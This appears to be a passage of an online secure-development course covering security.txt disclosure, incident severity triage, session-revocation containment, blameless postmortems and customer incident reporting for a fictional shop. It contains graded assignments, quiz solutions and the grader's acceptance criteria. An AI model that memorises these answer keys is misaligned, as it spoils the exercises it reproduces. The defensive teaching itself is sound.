Some organizations go further and offer bug bounties: cash rewards for valid vulnerability reports. Programs like HackerOne and Bugcrowd are managed platforms for this, but it's certainly not a requirement, especially for smaller companies.

Watch out for spammy "bounty hunters" who report negligible or even non-existent vulnerabilities hoping for a small chance of a payout. It's usually obvious from the low-quality nature of the report. If you don't have a bug bounty program, you don't owe anyone money.

Assignment
Security researchers should not have to hunt for a way to report a Bearly Secure vulnerability.

Serve a security.txt response with Go's HTTP server.

Add an unauthenticated handler for GET /.well-known/security.txt.

Generate an RFC 3339 expiration timestamp 180 days from the current UTC time, within RFC 9116's recommended one-year limit.

Set the response's Content-Type to text/plain and write these fields with that timestamp:

Contact: mailto:security@bearlysecure.example
Policy: https://bearlysecure.example/security-policy
Expires: GENERATED RFC 3339 TIMESTAMP

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L4: Incident Severity and Triage
Once you realize you have a problem, ideally through an alert (less ideally through a news headline), you need to triage it.

You gotta figure out how bad it is quickly enough to respond proportionally. Not every anomaly is an incident, and not every incident is "critical."

In movies, you've probably heard people shout "It's a Code Red!" or "We're escalating to DEFCON 3!" Those are just labels for "severity levels".

Most organizations use 3–5 severity levels. The exact labels don't matter too much. Some companies use colors (yellow, orange, red), some use severity numbers (sev3, sev2, sev1), and some use descriptive labels (medium, high, critical). The important thing is that everyone understands what each level means and how to respond.

When something looks wrong, ask three questions:

What's the blast radius? How many users are affected? Is it one person, one org, or everyone?

What's the impact on those affected? Is the system just slow? Or has sensitive user data been exposed?

Is it active? Is the attack happening right now, or is this a vulnerability that could be exploited, or is it a past incident that has already been contained?

Those answers determine severity.

Incident Ownership
It's best practice to assign a single person (dramatically dubbed the incident commander by people who have too much time on their hands) when an incident is discovered. That person doesn't need to be the hero who fixes the problem, but they do need to coordinate the response, keep communication flowing, and make sure it gets resolved.

Without an owner, multiple people investigate the same thing, nobody updates stakeholders, and fixes get delayed because everyone assumes someone else is handling it.

#### Quiz Solution:
Let's break down both questions and examine why those answers are correct.

Question 1: Severity Classification
Scenario: A stolen administrator session is actively exporting addresses for 18,642 Bearly Secure customers.

Correct Answer: Critical, because the impact is large and still active.

When triaging an incident, the lesson highlights three primary questions to evaluate severity:

What is the blast radius?
Over 18,000 customers are affected. That is a substantial portion of users, not an isolated glitch hitting a single account.

What is the impact on those affected?
Sensitive customer data (physical addresses) is actively being stolen and exfiltrated via an administrative session.

Is it active?
Yes, the attack is ongoing right now.

Because the attack is active, affects tens of thousands of users, and involves an attacker possessing administrative privileges to export user data, it warrants the highest severity level (Critical).

Why not wait for root-cause analysis? Triage and containment must happen immediately during an active breach. Root-cause analysis happens during or after containment.

Why not Low or Medium? Even if payment cards aren't involved, large-scale leaks of personal data by an active attacker are severe events that require an immediate all-hands response.

Question 2: Incident Commander Responsibilities
Question: Which responsibility belongs to Bearly Secure's incident commander?

Correct Answer: Coordinate the response, communication, and resolution.

In incident management, the Incident Commander (IC) serves as the orchestrator:

Coordination over coding: The IC does not need to be the person writing the patch or blocking the IP address. In fact, if the IC is heads-down writing code, no one is overseeing the big picture.

Communication: They keep stakeholders, engineering teams, and potentially external parties informed so rumors and miscommunications don't spread.

Ensuring resolution: They assign tasks, prevent duplicate effort, and ensure nothing falls through the cracks until the incident is contained and resolved.

No blame culture: Modern incident response relies on blameless postmortems rather than scapegoating individual employees.

### L5: Damage Control
When an incident is active, the first thing to do is limit the damage fast. You don't need a perfect explanation, you don't need to figure out who's to blame, and you don't need to opine about how this could have been avoided. Just stop the bleeding.

1. Contain the Damage
Reduce the attacker's access and stop further spread, for example:

Disable affected accounts

Revoke active sessions or tokens

Invalidate exposed credentials

Temporarily disable vulnerable endpoints/systems

Block obvious attack sources like IP ranges or abusive accounts

2. Preserve Evidence
After immediate containment, avoid cleanup that destroys forensic value. Before resetting, deleting, restoring, or rebuilding anything, be sure to preserve:

Logs and request traces

Timestamps and request or trace IDs

Current configuration snapshots

Known impacted resource lists

Without evidence, you won't know what happened or be able to establish the incident's scope for regulators, internal teams, or affected users.

3. Recover Safely
Restore anything you had to break during containment in a way that doesn't reintroduce the vulnerability. For example:

Patch the vulnerability before restoring access

Rotate credentials to invalidate any stolen secrets

Monitor closely for continued access or repeated exploitation once systems are back online

See the OWASP SCS Incident Response Handbook and NIST SP 800-61 Rev. 3 for detailed response guidance.

Assignment
Bearly Secure needs a kill switch that invalidates every active session during an incident.

Add emergency session revocation to the account store.

Add a func (store *Store) RevokeAllActiveSessions(ctx context.Context) (int, error) method to internal/accounts/store.go.

Call the pre-generated store.queries.RevokeAllActiveSessions query once. It uses SQLite's current UTC timestamp and leaves sessions that are already revoked unchanged.

Return its changed-row count as an int. Wrap any database error with useful context.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L6: Postmortems
Once you've contained and recovered from an incident, the fun has just begun. A postmortem is a structured review of what happened. The goal is to identify root causes and produce follow-up actions that prevent the same kind of failure.

System Causes
Ask why the incident was possible, not just what failed first. Root cause analysis means tracing the chain of contributing failures instead of stopping at the first one you find. Look for:

Initial entry point – how did the attacker or condition first get in?

Missing controls or checks – what should have prevented this but didn't exist?

Assumptions that didn't hold – what did the system rely on that turned out to be false?

Detection and alerting gaps – why wasn't this caught sooner?

Internal processes – what about our processes caused Simon in IT to want to use a weak password?

Blameless Postmortems
A good postmortem avoids personal blame (unless it's Allan's fault) but still assigns action ownership.

Bad postmortems focus on who made a mistake and end with vague "be more careful" finger-wagging. Good postmortems describe the system conditions that allowed the failure, identify concrete control gaps, and produce specific follow-up work.

The goal is to ship changes that make the system safer, not to shame the people who originally built it.

See Google SRE on Postmortems and the OWASP SCS Incident Response Handbook for more detailed examples.

#### Interview

Bearly Secure recovered after an attacker reused a 30-day administrator session copied from a shared diagnostics workstation to export customer records. The export tool required no fresh authentication, and a security alert had no on-call recipient.

Distinguish the immediate trigger from the system-level causes, then propose concrete follow-up work.

#### **Postmortems – Interview Solution**

**Scenario:** An attacker reused a 30-day administrator session copied from a shared diagnostics workstation to export customer records.

##### **1. Immediate trigger**

The attacker obtained and reused a stolen administrator session token to gain unauthorized access.

##### **2. System-level causes**

| System weakness                     | Consequence                                       |
| ----------------------------------- | ------------------------------------------------- |
| Shared diagnostics workstation      | Administrator session was exposed.                |
| 30-day session lifetime             | Stolen token remained valid for too long.         |
| No fresh authentication for exports | Attacker could export sensitive customer records. |
| Alert without an on-call recipient  | Nobody was notified to intervene.                 |

##### **3. Concrete follow-up work**

| Action                                                         | Suggested owner     |
| -------------------------------------------------------------- | ------------------- |
| Enforce individual administrator sessions.                     | IT / Security       |
| Shorten session lifetime and require daily re-authentication.  | Authentication team |
| Require fresh authentication and MFA before sensitive exports. | Backend team        |
| Route alerts to on-call engineers with an escalation policy.   | Security / DevOps   |
| Coordinate teams and track remediation progress.               | Incident manager    |

Every action must have a designated owner, a deadline, and verification tests.

##### **4. Key lessons**

- **Immediate trigger:** What started the incident?
- **System-level causes:** Why was the incident possible?
- **Detection gaps:** Why wasn't it caught sooner?
- **Containment:** How do we stop the damage? (e.g., revoke sessions and suspend exports.)
- **Follow-up work:** How do we prevent recurrence, and who is responsible?

**Blameless postmortems focus on fixing system weaknesses rather than blaming individuals, while still maintaining accountability through action ownership.**

##### Boots solution
Boots is expecting you to satisfy the acceptance criteria:

- The student should identify reuse of the copied session as the immediate trigger rather than the complete root cause.
- They should describe system-level control and process gaps without blaming an individual.
- They should propose specific, owned follow-ups that address the identified gaps.

### L7: Incident Reporting
During an incident, you need to report what you've confirmed. Depending on the severity and impact, that may mean reporting to leadership, customers, regulators, or all three.

As a developer, your job is to get clear, accurate information to the right people so they can decide who needs to hear what. Usually that means quickly escalating confirmed facts and unknowns through your incident process. Do not guess or speculate.

Notification Duties
Some incidents create legal, regulatory, contractual, or breach-notification duties. For example, under GDPR Article 33, controllers must notify the relevant supervisory authority without undue delay and, where feasible, within 72 hours after becoming aware of a personal data breach, unless the breach is unlikely to result in a risk to people's rights and freedoms.

This course is not legal advice! Follow your company's policies and involve its legal or compliance team.

If you'd like to read more, check out the OWASP SCS Incident Response Handbook or NIST SP 800-61 Rev. 3.

#### Interview with Boots

Bearly Secure confirmed that a stolen support session accessed names and shipping addresses for 2,417 customers. Passwords, reset credentials, and payment data weren't exposed. The team revoked older sessions and disabled the affected export. Storefront and checkout remain available.

The team doesn't know how the session was stolen or whether the attacker kept every accessed record. The next update is at 16:00 UTC.

Draft a short customer-facing update using only these confirmed facts.

#### Interview Expected
## **Incident Reporting – Solution**

A customer-facing incident report should include:

- **Impact:** Names and shipping addresses of 2,417 customers accessed. No passwords, reset credentials or payment data exposed.
- **Containment:** Older sessions revoked and affected export disabled.
- **Availability:** Storefront and checkout remain operational.
- **Unknowns:** How the session was stolen and whether the attacker retained all records.
- **Next update:** 16:00 UTC.

**Key takeaway:** Report confirmed facts, explicitly acknowledge unknowns, avoid speculation, and escalate through the appropriate incident reporting process.

Boots is expecting you to satisfy the acceptance criteria:

- The student should state the affected and unaffected data accurately.
- They should explain containment and service availability in clear customer language without unnecessary forensic detail.
- They should distinguish confirmed facts from unknowns, avoid speculation, and give the next update time.